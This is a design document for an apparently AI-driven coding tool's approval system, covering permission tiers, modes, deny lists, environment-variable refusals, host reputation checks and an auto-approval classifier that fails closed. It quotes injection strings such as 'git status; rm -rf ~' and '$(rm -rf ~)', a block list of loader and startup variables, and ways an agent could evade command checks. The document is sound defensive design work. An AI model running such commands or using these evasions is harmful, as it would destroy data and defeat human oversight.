# Approvals and safety

shhh runs things on your machine. Everything here exists to make sure that
happens only when you meant it to, and that when you decide, you are deciding
with the facts.

## The three tiers

Tools are read, write or execute, and the separation is structural rather
than a flag checked at call time: [one classifier names a call's
tier](#one-classifier-names-a-calls-tier).

## One classifier names a call's tier

Four surfaces put a call to a decision: the session's approval card, a
scripted run, a session a client drives over the protocol, and a child
answering to its parent. Each of them used to work out for itself which tier a
call sat at, and four copies of that reading agree on the day they are
written. The next tool that has to be answered for is added to whichever copy
the author was looking at, and on the other three it runs as something it is
not, with nothing going red. So there is one classifier, beside the policy it
feeds, and the four surfaces are its callers.

It is asked three things: the tool's name, the call's arguments, and whether
the surface asking has an answer for that tool at all — what it registered,
and the cards or rules it can answer one with. It returns the tier, the
action the policy is asked about, and whether the call is put to a decision.

- **Read** runs without one. It is dispatched by the path that has no case for
  anything else, which is what makes the tier safe to reach by default: a name
  nothing recognises lands there and is answered as a tool that does not
  exist.
- **Write** changes the tree: the two file tools and the writing half of git.
  It is answered the way an edit is — it applies where an edit applies, asks
  where an edit asks, and the read-only modes refuse it — and it carries the
  command line it stands for, so the deny list reads the act whatever tool
  spells it.
- **Command** runs a program or reaches past the tree: a command, a process
  start, a line typed into a running process, a fetch, and anything else a surface registered as needing an answer
  — a server's tool, a child, a memory, a question. Each is answered by its
  own kind: a command by the allowlist and the safety table, a fetch by its
  host, the rest by being asked. An edit grant answers none of them.

A name the classifier does not know, on a surface that has an answer for it,
sits at the command tier as the strictest kind there is: asked in every mode
that asks, refused in the two that write nothing. A surface that has no answer
for a name does not put it to a decision at all. The tier is a property of the
call and never of the surface, so no surface can resolve a write below write
or a command as an edit.

What a surface still decides is everything that is its own:

- **Which tools it has.** A conversation registers no runner, a child holds
  only its role's tools, and a fetch exists only where a fetcher does; that
  answer is the surface's and is handed to the classifier rather than
  re-derived by it.
- **How it asks.** The card, the run's flags and its judge, the client, the
  parent: each surface keeps its own answerer, and the standing refusals in
  front of it — containment, the deny lists, the safety table, the working
  scope — are asked in the order they always were.
- **What its card reads.** The path an edit names and the host a fetch leaves
  for are read by the surface's own previewer, because they depend on what
  the session has read and on its fetcher's policy, and a person can amend a
  command on the card after it was classified.
- **More, never less.** A surface may hold a call it could have let through;
  it may not let through one the classifier put to a decision.

What each site gives up:

- **The approval card** no longer decides which calls join its queue or what
  tier a generic card sits at. A tool's preview used to declare that it was a
  write; it now states only what the card shows, and the tier comes from the
  name.
- **The scripted run** no longer reads a call's tier off a chain of names. It
  keeps its flags, its judge and its runners.
- **The served session** no longer holds its own copy of which calls stop for
  the client. The gate it shares with the scripted run asks the classifier,
  and what the client is asked, and what a decline says, is unchanged.
- **A child** no longer classifies its own calls. It keeps rooting them in its
  worktree, reading what a command reaches against its scope, and its route to
  the parent's card.

The model is told nothing new. Every refusal it reads and every paragraph in
its prompt are the sentences they were.

## The five modes

How much has been decided in advance:

- **Manual** — every command and every write is asked.
- **Accept-edits** — writes proceed, commands are asked. This is the mode for
  work where the edits are the point and you will review them at the end. Two
  kinds of write are asked all the same: one that adds a secret, and one to a
  file the checkout's trust covers
  ([below](#a-write-to-what-trust-covers-is-always-asked)).
- **Auto** — a classifier decides, and asks when it is not sure.
- **Read-only** — nothing is written. Reading, searching and the inspection
  commands run as they do in every mode; a file edit and any other command are
  refused rather than asked about, because there is no answer that would let
  one through.
- **Plan** — read-only, and it ends on something: the session proposes an
  ordered list of what it would do, and you approve the plan rather than the
  steps.

The last two are one policy and two activities, which is why they are two
modes. Read-only is a bound on the session and nothing more — it is the mode
for a question you want answered without the answer being acted on, and it
does not ask for a plan or wait for one. Plan mode is the bound plus a piece
of work: deciding whether the approach is right, before any of it is worth
approving individually, and finishing with [a plan you can start a fresh
session from](coding-agent.md#an-approved-plan-is-an-artifact).

Neither is a safety mode with the volume turned up. A mode that refuses is not
a stricter manual: manual asks, and being asked is how work gets through.

A conversation has none of the five. Its toolset is the bound, so the one
policy it runs in is fixed, and it reads the web without a card
([`chat.md`](chat.md#a-conversation-has-one-mode)).

## A flow runs under its own policy

A backlog run, a grooming reading and a sprint plan each run under a policy
of their own, and while one is going that policy is what every call is
answered under, in place of the mode. A reading and a plan are read-only. A
run's policy is its current step's: auto where the step changes the tree,
plan where it reads — the research, the split, the review and the commit
message — and a fan-out's writers are held to the step's policy as children
are held to their parent.

The policy is not the session's mode. The mode is the person's, set by
shift+tab, `/permissions`, the settings screen or the plan card, and no flow
writes it: nothing is changed at the start, so nothing has to be put back at
the end, and a flow that ends by any road — finished, stopped, cancelled,
displaced or let go of at a new session — leaves the mode exactly as it was
set. The frame names both while they differ, the person's mode and then the
flow's ([the input frame](../interface/surfaces.md#the-input-frame)), and
`/permissions` says which one is answering.

The flow stands in for the mode rather than being ranked against it. The
readings are narrower than an auto session as often as a build is broader
than a manual one, so taking the more permissive of the two would let a
reading edit files, and taking the stricter would let no build write. What a
flow may not do is widen a session past read-only: in read-only or plan mode
a run whose steps write is refused before anything is written, and a session
put into either mode while a run is going is answered under its own bound.
The deny lists, the working scope and the containment refusal are answered
before a flow's policy exactly as they are before a mode
([below](#a-deny-list-is-answered-before-anything-can-allow)).

A turn the person starts while a run is going is theirs, not the run's: a
skill typed during the fan-out, a compaction or an MCP prompt is answered
under the session's mode, and the model is told that mode, so in a manual
session an edit on such a turn asks while the run's own stage turns go on
under the stage's policy. The run's writers keep the run's policy as their
ceiling, so a turn of the person's never holds a lane to manual mid-build.

## A deny list is answered before anything can allow

Two lists of command prefixes belong to the person and to nobody else. The
allowlist says what may run without being asked about. The deny list says
what may not run at all, and it is read first — before the allowlist, before
the session's own grants, before the mode, and before the classifier is paid
to think about it. `git push` or `terraform apply` on that list never becomes
a card, in any mode, headless included, with the flag that approves
everything set.

Deny beats allow because the two are answers to different questions. An
allowlist entry means "stop asking me about this"; a deny list entry means
"this is not a decision". A command on both is denied, and that is not a
conflict to resolve — a person who has said both has said the second one
about a narrower thing.

Both lists match the same way: the leading words of a command against the
words of an entry, so `git push` covers `git push origin main` and does not
cover `git pushall`. They read a chain differently, and deliberately. The
allowlist refuses to match a line carrying shell punctuation the shell would
act on, because a prefix it could be talked into misreading would be a grant; over-reading
there costs one prompt. The deny list reads every command the line will
actually run, because a refusal it could be talked into missing would be the
hole it was written to close. Over-reading here costs a refusal the reader
can see is wrong and can correct in one line of their configuration.

What "every command the line will actually run" covers is the next section:
the deny list and the list of dangerous shapes are asked the same question
about the same text, and they read it with the same code, so a spelling one
of them learns is a spelling both of them know.

A command written across lines is read the way the typed text below is: where
a backslash before a newline would make a shell join two lines, every rule that
refuses reads the command as written and then joined, each on its own, and the
strictest answer stands, so `tou` and `ch x` across a continuation is a `touch`
to the deny list, the safety table, what a command destroys and the path
refusals. A word either reading shows is judged, which over-reads a continuation
a shell would not make, inside single quotes or a comment. A shell run by the
command tool, a process start, a child agent's command and the one-shot command
that is run from the result screen are read alike, and the card, the prompt and
the record show the command as written, once. The rules that allow read only the command as
written, and the allowlist and the inspection list refuse any line that holds a
line end, so a continuation is never what lets a command through.

A refused command draws the rule denial, not yours, and the reason names the
list so the reader knows which file to open. What the model is told is that
the command will not run in this session however it is spelled, and nothing
about where the list lives: the list is the user's, and a refusal that came
with editing instructions would be handing over the way around it. Neither
list is reachable by any tool. A checkout can add to either through its own
settings file, and only add — a repository may refuse one more command here
and may never take away a refusal the person holds everywhere.

**What the model types into a running process is a command too.** An approved
shell or interpreter would otherwise be a way to run anything with no card,
no deny list and no safety check, since a line typed into it runs like one.
So the text is its own act at the command tier, whose line is the text exactly
as written, marked as typed rather than rebuilt as a command under the
program's name — a prefix grant for `python3` would then cover every later
line. The rules that refuse read it as a line: the deny list reads each line
of it, and the safety table, what it destroys and the absolute paths it writes
read it as they read a process start, which has no directory of its own to
resolve a relative path against. A carriage return is a line end to a
terminal, so the rules read it as one. Where a backslash before a newline
would make a shell join two lines, the rules read the lines as typed and then
the lines joined, because a shell does not continue a comment and which
reading is the shell's depends on quoting this does not parse; a word either
reading shows is judged, and the card shows the text once, as typed. The bytes
written stay as they were given. Text carrying a control character other than
a newline or carriage return — a tab, a delete, a backspace, a kill-line, a
literal-next, a NUL, an interrupt — is one nobody can read reliably, since
the terminal rewrites or completes the line before the program sees it. It is
flagged like a dangerous command: it is put to the person under every grant,
and an unattended run refuses it even with `--yes`. The way to interrupt a
process is the process tool's signal action, which is no typed text and is
decided as stopping is
([a started process](containment.md#a-started-process-is-contained-too)). A line built across calls
(`tou`, then `ch x`) is read whole: shhh keeps, for each process and in memory
only, what was typed into it since its last line end, so the line a call is
judged on is that text joined to the call's own. The card shows the joined line
and marks what was typed before in a row of its own, in clear, only when there
is some. A line end ends it, except one a backslash continues, which a shell
joins to the next line. What is kept is what was written: a call that is
refused, denied, declined or fails to write leaves it as it was, and it dies
with the process. What is kept can be stale, since a program may take typed
text without a line end, and one stale byte may sit in front of a line that
really is continued. So what was typed since the line began is kept call by
call, and the rules read the call joined to what each earlier call left open,
from the start of any of those calls, each as typed and with its backslash
continuations joined. The readings are separate, each given to every rule that
refuses (the deny list, the safety table, what a line destroys, the protected
and git-run paths, the working scope), and the strictest answer stands, so a
quote or a comment the earlier text left open hides none of the call's own
bytes. A program that consumed only part of what one call typed, and left the
rest of that call's line open, leaves a reading the rules do not make, so a
word built across that call and the next can be missed: this reading is a best
effort over what was written, and containment is the boundary. A stale
remainder can cost a prompt.

A line end clears what was kept, except a line end a backslash continues: an
odd run of backslashes before a newline leaves the line open, because a shell
joins what follows it, so a remainder that ends in one is not cleared by a
bare newline; a newline not preceded by an odd run of backslashes is. The
program may have taken the remainder, and nothing here can tell. A line that
would stand longer than a terminal keeps, four kilobytes, without its end, or
across more than sixteen calls, is refused before it is written, and the model
is told to end it with some text and a newline in one call, or type less at
once, since a bare newline after a backslash only continues the line.

The rules read typed text as written. What an interactive program does with it
afterwards is beyond them: a shell's aliases, its history expansion (`!!` and
`!tou` are not rows of the safety table), its variables and functions. That is
why typed input always shows a card unless the person granted every command,
and why containment, not this reading, is the boundary.


The rules that allow do not answer typed text: the inspection
list, the allowlist, a prefix, exact or turn grant and `--allow` are each
written about a program's own command line, which says nothing about text in
whatever language the running program speaks. The two read-only modes
therefore refuse typed text, since they run only what the inspection list
names. What answers it is the blanket command grant (`/permissions allow`,
`--yes`), which answers every command, the classifier in auto mode, and the
person on the card, which offers no always key and shows the first line and a
count, with a key that opens every line of it.

The standing rules are one assembly, and every door a gated call comes
through asks it. There are two doors. The session's screen puts what it
cannot answer to a person on a card; a run with nobody in front of it — a
scripted run, a served session — answers from its flags, its judge, or a
refusal. Both ask the same rules first: the two deny lists, what a command
destroys that no session may, the containment requirement, and what a call
reaches behind the containment's deny mask. A rule added for one door is
therefore answered at the other. What each door answers once the rules have had
their say stays its own: grants, the mode and the card on the screen;
`--yes`, `--allow`, the judge and the refusal where nobody can be asked on
the other. Nothing the assembly holds can allow a call — it only refuses —
so sharing it gives neither door a yes it did not already have.

### A start's environment is part of what is approved

A process start can set variables of its own, and the card says so: one `env`
row for each pair, as the model wrote it, sorted by name. A value that holds a
newline, an escape or any other character a terminal acts on is shown quoted
with each escaped, so it cannot add a row or move the cursor, and a start that
sets variables offers a key that opens every pair whole, because a row clips a
long value. The values are the model's own text and can be a secret. They
are on the card, and the classifier is shown the call as the model wrote it.
Like every tool call's arguments they are also in the conversation and
wherever the conversation goes: the saved session and its export, the
transcript, the served approval request and the unattended stream's tool-call
event. What never carries a name or a value is the shared log, which keeps the
program a refusal names, and the session record's decision row, which holds no
content by construction.

A start that sets variables is a different act from the same command without
them, so a standing rule written for the command does not answer it. The line
the rules that allow read is the shell's own spelling of it,
`NAME=value … command`, with a value quoted where the shell would need it: an
allowlist entry, a prefix, an exact or turn grant and `--allow` match it only
where they spell the pairs, as the person would type them at a shell. A value
holding whitespace other than a plain space, or a control character, matches
no entry, because the matcher reads any whitespace as a space and the program
is handed the value as it is. The inspection list never matches it, so it is
not read-only. The rules that refuse read the command alone, so the deny list
and the destroy rule answer a start the same with or without its variables.
The blanket command grant and `--yes` answer it as they answer every command.
An allowlist entry for a command therefore no longer answers a start of it that
sets an environment; a person who wants one waved through writes the pairs into
the entry.

Some variables are refused outright, with the name, before any card is built
and again at the spawn: those that name code loaded, or a program run, before
the command's own line is read. They fall in seven groups. The dynamic loader's
(`LD_*`, `DYLD_*`, `GCONV_PATH`) tell it what to load. An interpreter's startup
and module paths (Node, Python, Perl, Ruby, Java, `GOFLAGS`, `GOENV`, and the
Rust compiler and its wrappers) name code the interpreter runs first. The
directories a tool reads its configuration from (`XDG_CONFIG_HOME`,
`CARGO_HOME`) are refused because that configuration can name a program to run:
an alias, a hooks path or a compiler wrapper. A shell's startup (`BASH_ENV`, `ENV`, `ZDOTDIR`,
`PROMPT_COMMAND`, `SHELLOPTS`, `BASHOPTS`) names a file the shell runs. Git's
programs and configuration (`GIT_CONFIG_*`, the ssh, editor, pager, askpass,
proxy and external-diff programs, and the directories git reads from) name a
program git runs or a configuration it reads. The editor and the pager a tool
opens (`EDITOR`, `VISUAL`, `PAGER`, `LESSOPEN`) name a program run later and
not first, and are refused all the same: git's own spellings of them are, and
these are what it falls back to. And ssh's askpass program and agent socket. `PATH` and `HOME` stay the session's. A variable that does not
load code on its own, such as a port, a timezone or `NODE_ENV`, is allowed,
and names are compared whatever their letter case. The process tool's
description lists every refused name, so the model learns the list from its
definition and not by trying.

Under containment the pairs go to the program inside by the mechanism's own
means, and the host program that does the wrapping is not given them: a
container engine's client reads its own environment for where it connects and
what it runs, and a pair meant for the program inside must not steer it. The
session's declared secrets are still handed to it, as the engine takes them by
name.

This is the start's own `env` argument. A line written into the command
itself (`LD_PRELOAD=x cmd`, `env LD_PRELOAD=x cmd`) is the shell's to read,
and the safety table has no row for it.

### The allowlist reads quotes the way the shell does

An allowlist entry, and the inspection list the two read-only modes run, is a
prefix, and the one thing a prefix must never do is carry a second command:
`git status; rm -rf ~` begins with `git status`. So the guard refuses a line
in which the shell would act on any of `;`, `&`, `|`, `<`, `>`, `(`, `)`, `$`
or a backtick — a chain, a pipe, a redirect, a subshell or a substitution.

It reads the line's quoting as the shell will. Inside single quotes every
character is text. Inside double quotes the punctuation is text too, except
`$` and the backtick, which still substitute there and are refused. Outside
quotes a backslash makes the next character text, which is also how a quote
character can stand outside any quoted part. So `go list -f
'{{.ImportPath}}|{{len .GoFiles}}' ./...` is a `go list`, because the shell
never sees that pipe, while `git status "$(rm -rf ~)"`, `` git status `id` ``
and `cat a | sh` match nothing. A line whose quote never closes matches
nothing, and neither does a line that runs past a newline, quoted or not: a
`#` in front of the quote makes it a comment and the next line a command, and
telling the two apart is not worth the prompt it would save. The reading is
for the POSIX shell commands run through; on Windows, whose shells quote
otherwise, any of the punctuation anywhere still refuses the line.

The deny list is not given the same leniency, and that is the agreement
rather than a break in it. A line the allowlist reads as one command, the deny
list reads that command in too; a line the shell would run as two, the
allowlist refuses and the deny list reads both. Where the deny list over-reads
a quoted string as a command, it costs a refusal the reader can see is wrong.

The inspection list's own flag guards read the same unquoted words the
program will be handed, so `find . '-delete'` is the `-delete` it is.

### The inspection list is read-only invocations

The inspection list is a set of read-only invocations, not of program names.
`git branch` lists and `git branch topic` makes a branch; `sort go.mod` reads
and `sort -o out go.mod` writes; `rg foo` searches and `rg --pre ./x foo` runs
a program. An entry is matched on its leading words and then on the rest of the
line: a flag that writes a file, runs another program or rewrites configuration
refuses the line, and so does an operand that names a file to write (`uniq in
out`), a name to set (`hostname name`) or a clock to set (`date -s`). The
version entries (`node --version`) and `env` take nothing after them. A flag
is matched however the program would take it: a short flag is found inside a
cluster (`rg -uz`), and a long flag is found abbreviated (`sort --out=x`, `git
log --outp`), as `getopt_long` and git read it. Any `--` word that is a prefix
of a banned long flag refuses the line, even where the program would call the
prefix ambiguous, because refusing more than the program accepts is the side
to be wrong on; a bare `--` and a word that is no banned flag's prefix are
unchanged. The Go read verbs (`go list`, `go doc`, `go mod
graph`, `go mod why`) are closed by list instead: a flag not on the verb's short
safe list is refused, and so is a `-f` template that does more than print
fields, so a flag Go adds later fails closed. Nothing on the list writes, runs a program or
reaches a shell in any mode, plan and read-only included. What a person wants
beyond that is their own allowlist entry, which skips these guards and is theirs
to answer for.

A git on the list starts no diff driver, signature verifier, merge driver or
pager the checkout's configuration names. It runs, like every command the
session runs, with the switches git lets an environment set: no file watcher,
no signature verifier unless asked, no pager, a submodule's changes in their
short form, a merge commit's changes shown against each parent rather than
re-merged, and no optional lock, so a status does not rewrite the index
([`containment.md`](containment.md#the-hosts-own-git-runs-nothing-a-command-wrote)).
A flag that turns one of those programs back on — `--textconv`,
`--show-signature`, `--remerge-diff`, `--diff-merges`, `--submodule`,
`git describe --dirty` —
refuses the line, and so does a format that asks for a signature to be
verified. A diff driver — an external diff, a driver's command, a text
converter — only a flag turns off, so on a checkout you have not trusted,
`git diff`, `git show`, `git log`, `git blame` and `git stash list` are
refused where the checkout's own configuration names one, or cannot be read,
unless the line says `--no-textconv --no-ext-diff` (a blame,
`--no-textconv`); the refusal tells the model that spelling. A format the
checkout's own configuration names that verifies a signature no flag turns
off, so there `git log`, `git show`, `git stash list` and `git shortlog` are
refused whatever the line says, and the model is told no spelling avoids it.
Both are answered before any mode, grant, flag or judge, as the deny list is.
A trusted checkout runs them as typed: that is the line trust draws for a
commit's hooks ([below](#the-writing-half-of-git-is-a-tool-too)). A driver or
format in your own global configuration is yours and is not read. Two things
the checkout names still run, as they do for the host's own reading of the
tree
([`containment.md`](containment.md#the-hosts-own-git-runs-nothing-a-command-wrote)):
a clean filter, on a status or a diff of a filtered file whose modification
time moved, and the index-change hook, on a diff that finds a file whose
modification time moved and whose content did not, since a diff refreshes the
index whatever the lock switch says.

The blast-radius block on an approval card reads the same table. A command the
list refuses is never reported as touching nothing: it is a write, or "shhh
cannot tell what it writes", so the card never says less than the list does.
The model is told in the read-only and plan paragraph that these commands run
in their read-only form and that a flag or operand that writes or runs a
program is refused.

## The model is told what read-only mode runs

A read-only session refuses every command but inspection, and a model that
does not know which commands those are learns them the expensive way: it
tries a linter, a build, `make`, a test run, and each guess is a refused call,
a card in the feed and a round of the turn. One turn has been seen to spend
five of them before it answered. So the paragraph the two read-only modes add
to the prompt prints the inspection list itself — the built-in commands and
the person's own additions — together with one line of the quoting rule above:
each command runs on its own, and a pipe or a chain outside quotes is
refused. One sentence says what is refused by its shape, any other command and
every write, and names the reading tools as the way to read instead, each only
where the session holds it, as the toolbox does.

**The list is generated, not written.** A paragraph that described the list in
prose ("e.g. `ls`, `wc`") was a second copy of it, and a second copy drifts:
an entry added to the list would never be offered, and one taken off would
go on being promised and refused. Printed from the list the policy reads, the
paragraph cannot name a command that will be refused or leave out one that
would run. A child in a read-only mode reads the same paragraph, from the same
list, with its own toolset.

**The refusal repeats it.** The paragraph is read once, near the top of a long
conversation; the refusal is read at the moment the model is choosing its next
command, which is when it needs the list. So a refused command comes back
named, with the list that would have run and the fact that no approval can run
anything else. A model that has just been told what runs picks from it rather
than guessing again.

**The list is capped.** The paragraph rides every request the mode makes, so
its size is paid for on each of them. The cap is above the built-in list's
length, so the built-in list is always printed whole; only a person's long
list of additions is cut, and what is cut is counted ("and 40 more") rather
than dropped silently, so the model knows the printed list is not the whole of
it. The paragraph's growth is held by a test the way the toolbox's is.

## A host is granted once

In a coding session a fetch is asked about like any act that leaves the
machine (a conversation reads without asking, since nothing it does can change
anything), and the card that asks about it names one fact above the others:
the host the request leaves for. So the host is what `[a]` grants. Pressing it on
`docs.python.org` means the twentieth page of that documentation site is not
the twentieth card, and in auto mode it is not twenty classifier rounds
either — the classifier is asked whether a URL is an outbound channel worth
stopping for, and the grant is the person having already said this host is
not.

The unit is the host and neither the URL nor the domain. One URL is one
page, which would grant nothing worth having. The registrable domain is
every subdomain a company will ever publish, which is not what anybody read
on the card. The host is what the card printed and what the person looked
at, so it is what the grant is made of — exactly, never as a suffix.
`docs.python.org` does not grant `python.org`, and it does not grant
`docs.python.org.evil.test` either.

A host the public lists warn about — young, disposable or listed — is never
offered the grant, at any width and in any mode: a grant is a standing yes,
and a warning is the lists asking for each fetch to be answered on its own,
so the answer on that card is for that one fetch and the card says why the
key is missing. Vouching for such a host for
good is `web.allow_hosts`, which is written down rather than pressed.

A host grant is the session saying it may talk to that host, whichever tool
does. In auto mode, where a contained command reaches only the hosts you
allowed, the same grant lets a command reach the host, and a command refused
a host offers this grant on its next card
([`containment.md`](containment.md#auto-modes-commands-reach-only-the-hosts-you-allowed)).

A grant is a session's, and it travels the way the other grants travel: it
is listed by `/permissions grants`, counted on the status line, taken back
by `/permissions revoke`, and inherited by every child the session spawns.
A child arrives with the set and has no way to add to it — the supervisor
reads the parent's grants at every decision and nothing points the other way
— so a fan-out cannot widen what the person answered for. The spawn card
says so, listing the hosts the child arrives with.

The standing form of the same thing is `web.allow_hosts` in the
configuration, and `web.deny_hosts` is the refusal that beats it, read
before the grant, before the mode and before the classifier, exactly as the
command deny list is. A checkout may add to the deny list and may never add
to the allow list: which commands a repository refuses is a fact about the
repository, and where a session's reads leave for is not.

There is one place a grant could widen itself where nobody would see it: a
redirect is the granted host choosing the next host. So a hop that starts on
a granted host is not followed to a host nobody has answered for, wherever
in a chain of redirects it falls. The fetcher stops and names the URL to ask
about, and the next call draws that host's card. A hop that starts anywhere
else follows its redirects — a fetch approved on a card was the person
answering for that request, and a redirect is part of what a request is —
and a session holding no grants is not held anywhere by this rule.

## A host is read against the world before it is judged

Auto mode's classifier judges a fetch mostly on where it goes, and a host's
name alone says little: a documentation site everybody reads and a domain
registered yesterday are the same string to a model that has never heard of
either. So before a fetch is judged its host is read against public lists,
and the reading is one of five words:

| Standing | What says so | What it changes |
|---|---|---|
| `known` | shhh's own short list, or the top ten thousand of the [Tranco](https://tranco-list.eu) ranking | auto mode lets the fetch through without asking the classifier |
| `young` | a feed of domains registered in the last ten days ([NRD](https://github.com/cenk/nrd)) | a fetch the classifier would have allowed is put to you |
| `disposable` | the [disposable-domains](https://github.com/disposable-email-domains/disposable-email-domains) list | the same |
| `listed` | [URLhaus](https://urlhaus.abuse.ch) malware hosts, or the [StevenBlack](https://github.com/StevenBlack/hosts) blocking list | the same |
| `unknown` | no list names it, or no list could be read | nothing |

**The reading advises and never widens.** It is evidence for a classifier and
stands in for one where it is sure; it is never asked to stand in for a
person. `manual` and `accept-edits` still put every fetch on a card, a known
host included, and a conversation reads the web without asking whatever the
lists say. What a list warns about can only move an answer toward asking: the
classifier's no still refuses, and its yes becomes a card saying which list
spoke — `ask · registered in the last 10 days (nrd)`. A known host is let
through with the list named on the row: `auto-allowed · known host (tranco
top 10k)`. In a run with nobody to ask, the card is a refusal naming the
same list. A sub-agent's fetch and an unattended run's are read by the same
function and answered by the same rule.

**Your own lists outrank every reading.** `web.deny_hosts` refuses a host the
ranking calls known, and `web.allow_hosts` lets through a host a list warns
about (a grant made with `[a]` before a list named the host stands too; the
key is not offered once one has). A list is somebody else's opinion of
the internet; the two host lists and a grant are yours about this session.
`web.reputation_off` turns any list off, shhh's own included.

**A list that cannot be read says nothing.** A list is third-party data
landing in a decision, so a copy that is missing, malformed, or older than
its window names no host — and a host no list names is `unknown`, which
changes nothing. A failure can therefore never make a host known. The lists
are downloaded into the cache directory the way the model data is: behind the
first fetch a session decides, at most once per process, never while
anything waits, with a failed download remembered for an hour. The ranking
and the disposable list ship inside the binary as the floor under the
download; the new-domain and malware feeds do not, because a snapshot of
this week's new domains is wrong by the time the binary is installed. Each
list is asked for again after its own refresh — a day for the feeds that
move daily, a week for the ranking — and stops answering past its window.
`shhh doctor` names each list's age.

**The ranking vouches for a site, not for what is sent to it.** Tranco ranks
registrable domains, so its word stops at the public suffix list's boundary:
`anything.github.io` or `anything.workers.dev` is a site of its own and is
not covered by the platform's rank. And a URL carrying a query string is
never known by the ranking, because a query string is how a GET carries data
out and a popular site says nothing about who reads it — Telegram's bot API
sends a message on a GET. Such a fetch goes to the classifier as before.

**shhh's own list is short, and it is shhh's.** It holds the sites a coding
session reads every day, each run by one organisation across every host
under its name, so an entry covers its subdomains: anthropic.com,
claude.com, openai.com, github.com, gitlab.com, stackoverflow.com,
stackexchange.com, serverfault.com, superuser.com, go.dev, golang.org,
python.org, pypi.org, rust-lang.org, docs.rs, crates.io, nodejs.org,
npmjs.com, typescriptlang.org, developer.mozilla.org, ruby-lang.org,
rubygems.org, kotlinlang.org, swift.org, dev.java, docs.oracle.com,
learn.microsoft.com, cppreference.com, php.net, postgresql.org, sqlite.org,
git-scm.com, kubernetes.io and docs.docker.com. It is short because every
entry is a site auto mode reads without a second opinion; anything a person
wants beside it belongs in `web.allow_hosts`, where it is theirs.

## A read-only role is granted once

Starting a sub-agent is gated for the same reason a fetch is: it spends
something. The card names one fact above the others — which role — so the
role is what `[a]` grants, exactly as the host is on a fetch card. Pressing
it on a researcher means the next fan-out of researchers is not the same
card again, and the reader has answered the question the card asks, which is
what a child of that role is given.

Only a role that changes nothing is offered it. A writer hands back a patch,
and the patch is the decision that matters; its spawn card is where the
person reads what it will claim, so there is nothing there to wave through.
The grant is the role and never the child: a name is one agent, which would
grant nothing worth having, and the roles are a closed set the session
loaded.

There is one length and no choice to make. A role grant is already exact —
there is nothing narrower than a role — and a fan-out happens once in a turn,
so a grant that expired with the turn would cover the card in front of the
reader and nothing after it. It is a session grant like the others: listed by
`/permissions grants` with when it ends, counted on the status line while it
stands, and taken back by `/permissions revoke agents` or by a revoke of
everything. The mode still answers first — a grant answers a question the mode
left open, never one the mode has closed — so plan mode refuses a spawn the
session waved through in some earlier mode.

## The classifier fails closed

Auto mode's classifier never approves on error. A timeout, a malformed answer,
an unreachable provider — each falls back to asking the human. There is no
path through the code where "we could not decide" becomes "yes".

This is worth stating as a commitment because the opposite is the natural way
to write it. A classifier that returns a boolean gets a zero value, and the
zero value has to be the one that costs nothing.

**A classifier's no is put to the person where one is there.** The classifier
is told to say no when it is unsure, which is right for what it guards: it
must never be the reason something ran. But a no from something unsure, in
front of somebody who can answer, is a question for them — and refused
instead, it turns a wrong judgement into a round of the person re-explaining
the task to a model they cannot see. So in a session with a person in front of
it, the call becomes a card: the classifier's sentence is on it, under the
severity, and the answer that costs nothing is offered last, the way a flagged
command's is ([below](#severity-moves-the-default)). Nor is a grant offered,
as none is on a flagged card: a grant answers before the classifier, so it
would wave through every later call of the shape just judged, none of them put
to anyone. A yes runs this one and a no
refuses it, and the model reads either as it reads any card's answer. The
classifier only ever moves a call toward a person, never away from one: the
one flagged command it may answer for is put in its hands by a proof the
rules make, not by anything it says ([a delete of
scratch](#severity-moves-the-default)).

The same holds for a child: its classifier's no is routed to the session's
card with its other requests
([`subagents.md`](subagents.md#a-child-answers-to-the-session)).

Nothing the classifier is never asked about is moved by this. The deny lists,
a required sandbox that is missing, a path no grant can reach, and plan or
read-only mode all answer before it, and still refuse without a card.

The record keeps the two apart: the classifier's verdict is a row of its own,
a denial by the classifier, and the person's answer is the row after it — so
how often a person overturned the classifier is a share of the denials they
answered, which `shhh observe` draws and a comparison carries
([`sessions-and-memory.md`](sessions-and-memory.md#observations-are-what-the-session-did)).

An allow has no card to be answered at, so its overturn is the person
stopping the turn while the call it let run is still running: a decision row
of its own, a deny under the reason `user-stop`, written right after the
allow. `shhh observe classifier` sets the backends side by side from these
rows: for each classifier backend the window's sessions ran on, its verdicts
and how many allowed and denied, the median and worst time to a verdict, what
a verdict cost (the ledger's classifier origin, kept on the session row, over
the backend's verdicts), how many of its denials the person then allowed at
the card, and how many of its allows the person stopped. A classifier that
failed closed reached no verdict and is not counted. A call that finished
before the person stopped the turn, or a stop in a headless run, is not an
overturn and writes no row.

Where there is no human to fall back to — a scripted run in auto mode, a
served session told nobody is attached, a backlog stage, a child with no route
to a card — the fallback is a refusal instead, and a classifier's no stands as
the refusal it is: the same commitment with the one remaining answer taken
away ([`headless.md`](headless.md#auto-mode-fails-closed)).

## The classifier can answer as a probability

The classifier is asked for a verdict in words by default: allow or deny,
and a sentence saying why. A gateway that serves a model's Decisions API can
ask it a different way, with `behavior.classifier_backend = "decisions"`:
the same evidence and the same rules, put as one question — may this call
run unasked? — that the model answers with a probability rather than a
reply.

**The threshold is the bar that probability has to reach.**
`behavior.classifier_threshold` is a percentage: at or above it the call
runs, below it the classifier has said no, and a no is what it always was —
a card where a person is there, a refusal where nobody is. The default sits
well above even odds because the two mistakes do not cost the same: a false
allow runs something nobody watched, and a false deny in front of a person
is a question they answer. It is provisional until the eval's comparison of
the two backends settles it. A checkout may set neither key: a lower bar
removes refusals, the backend leaves a replaced wording unsent and with it
whatever refusals that wording added, and a checkout may add a refusal and
never take one away.

**Every way of not getting a probability fails closed.** A model that does
not offer the API, a request that fails or runs out of time, an answer
missing for the question, and a refusal to answer are each the classifier
failing, and each ends where [any failure does](#the-classifier-fails-closed):
a card in front of a person, a refusal with nobody there. A refusal is the
model's answer to this evidence, so it is not asked again; a failed request
gets the retries a completion would.

What this gives up is the reason. The card's sentence becomes the
probability and the threshold rather than the model's account of the call,
which is a worse sentence for someone deciding whether to overturn a no —
and whether that matters is what the comparison is for. The eval's table is
one answer; `shhh observe classifier` is the other, from your own sessions on
each backend. A replaced wording
is not sent to this backend, since it is written for a reply in words that
the backend does not give, and the doctor says so. The explanation a card
offers reads with the classifier's model on the other backend; on this one
it takes the rest of the cheap chain instead, because a model that answers
decisions may answer nothing else.

The record keeps the backend beside the classifier's model on every
session, and the time each verdict took on its row, so sessions on one can
be set against sessions on the other
([`sessions-and-memory.md`](sessions-and-memory.md#what-a-session-ran-under)),
and `shhh eval --classifier-backend decisions` puts the classifier table to
it so two baselines can be read against each other
([`evals.md`](evals.md#a-false-allow-is-not-a-false-deny)).

## A write that adds a secret is always asked

